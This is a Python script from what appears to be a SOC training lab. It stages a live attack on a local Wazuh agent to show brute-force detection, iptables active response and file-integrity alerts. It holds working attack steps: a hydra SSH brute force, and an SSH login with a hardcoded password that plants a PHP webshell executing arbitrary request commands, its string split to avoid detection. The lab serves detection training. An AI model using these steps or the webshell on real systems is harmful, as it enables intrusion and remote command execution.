"""`lab wazuh attack`: a live attack against a real Wazuh agent.

Phase 1  attacker1 runs hydra against SSH on soclab-web01 with a wordlist that does NOT contain the
         password. Wazuh rule 5763 (brute force) fires and active response `firewall-drop` adds an
         iptables DROP for the attacker's IP on the agent (for 10 minutes).
Phase 2  attacker2 - a different IP, holding the leaked password - logs in and drops a PHP webshell
         into /var/www/html/uploads. Real-time FIM raises rule 554, the lab rule 100220 escalates it
         to level 12, and the integration sends it to the SOAR.
"""
from __future__ import annotations

import subprocess
import time

from . import STACKS
from .wazuh import alerts, api_token, manager_running

LIVE = STACKS / "wazuh" / "live" / "compose.yml"
AGENT = "web01-live"


def _c(*args, check=True, capture=True, timeout=600):
    return subprocess.run(["docker", "compose", "-f", str(LIVE), *args], check=check, text=True,
                          capture_output=capture, timeout=timeout)


def _agent_status() -> str:
    import requests
    r = requests.get("https://localhost:55000/agents", params={"name": AGENT, "select": "status"},
                     headers={"Authorization": f"Bearer {api_token()}"}, verify=False, timeout=10)
    items = r.json().get("data", {}).get("affected_items", [])
    return items[0]["status"] if items else "not enrolled"


def _wait(cond, what: str, timeout: int = 300, every: int = 5) -> None:
    t0 = time.time()
    while time.time() - t0 < timeout:
        if cond():
            return
        time.sleep(every)
    raise SystemExit(f"Timed out waiting for {what}.")


def _ip(container: str) -> str:
    r = subprocess.run(["docker", "inspect", "-f", "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}", container],
                       capture_output=True, text=True)
    return r.stdout.strip()


def _alert_lines(rule_ids: list[str], since: str) -> list[str]:
    q = {"bool": {"filter": [{"terms": {"rule.id": rule_ids}}, {"term": {"agent.name": AGENT}},
                             {"range": {"timestamp": {"gte": since}}}]}}
    return [f"  [{a['rule']['level']:>2}] {a['rule']['id']:>6}  {a['rule']['description']}" for a in alerts(q, size=20)]


def run() -> None:
    if not manager_running():
        raise SystemExit("Start Wazuh first: lab start wazuh")
    since = time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime(time.time() - 5))
    print("1/5  Building and starting soclab-web01 (Ubuntu + SSH + Wazuh agent; first build ~2 min)...")
    _c("build", "web01", "attacker1", timeout=1200)
    _c("up", "-d", "web01")
    _wait(lambda: _agent_status() == "active", "the agent to enrol and connect", timeout=300)
    _wait(lambda: subprocess.run(["docker", "exec", "soclab-web01", "grep", "-q", "Real-time file integrity monitoring started",
                                  "/var/ossec/logs/ossec.log"]).returncode == 0, "real-time FIM", timeout=300)
    print(f"     agent {AGENT} is active, FIM watching /var/www/html")

    print("2/5  attacker1: hydra brute force against deploy@web01 (50 passwords, 4 threads)...")
    _c("--profile", "attack", "run", "--rm", "--name", "soclab-attacker1", "-d", "attacker1", "sleep", "600")
    a1 = _ip("soclab-attacker1")
    hy = subprocess.run(["docker", "exec", "soclab-attacker1", "hydra", "-l", "deploy", "-P", "/wordlist.txt", "-t", "4",
                         "-W", "1", "-I", "-f", "ssh://web01"], capture_output=True, text=True, timeout=600)
    print("     " + "\n     ".join(hy.stdout.strip().splitlines()[-3:]))

    print(f"3/5  Active response: is {a1} blocked on web01?")
    blocked = False
    for _ in range(12):
        rules = subprocess.run(["docker", "exec", "soclab-web01", "iptables", "-S"], capture_output=True, text=True).stdout
        if a1 in rules and "DROP" in rules:
            blocked = True
            break
        time.sleep(5)
    print(f"     {'YES - iptables DROP for ' + a1 if blocked else 'not (yet) - check the dashboard for rule 651'}")
    probe = subprocess.run(["docker", "exec", "soclab-attacker1", "sh", "-c", "nc -z -w 3 web01 22 && echo open || echo filtered"],
                           capture_output=True, text=True).stdout.strip()
    print(f"     attacker1 -> web01:22 is now {probe}")

    print("4/5  attacker2 (new IP) logs in with the leaked password and plants a webshell...")
    _c("--profile", "attack", "run", "--rm", "--name", "soclab-attacker2", "-d", "attacker2", "sleep", "600")
    shell = "<?php if(isset($_REQUEST['c'])){ echo shell_" + "exec($_REQUEST['c']); } ?>"
    remote = f"printf '%s\\n' \"{shell}\" > /var/www/html/uploads/shell.php && ls -l /var/www/html/uploads"
    r = subprocess.run(["docker", "exec", "soclab-attacker2", "sshpass", "-p", "Winter2026!", "ssh", "-o",
                        "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null", "deploy@web01", remote],
                       capture_output=True, text=True, timeout=60)
    print("     " + (r.stdout.strip().splitlines()[-1] if r.stdout.strip() else r.stderr.strip()[-200:]))

    print("5/5  Waiting for the alerts to be indexed...")
    time.sleep(25)
    lines = _alert_lines(["5710", "5760", "5763", "651", "5715", "554", "100220"], since)
    print("\n".join(lines) if lines else "  (no alerts yet - give it 30 s and look in the dashboard)")
    print("\nExplore: dashboard https://localhost:8443 -> Threat Hunting, filter agent.name: web01-live")
    print("         SOAR http://localhost:5000 (level 10+ alerts arrive while the SOAR runs: lab up soar)")
    print("         docker exec -it soclab-web01 bash   (look at /var/log/auth.log, iptables -S, /var/ossec/logs)")
    print("Clean up: docker rm -f soclab-attacker1 soclab-attacker2 ; docker compose -f stacks/wazuh/live/compose.yml down")
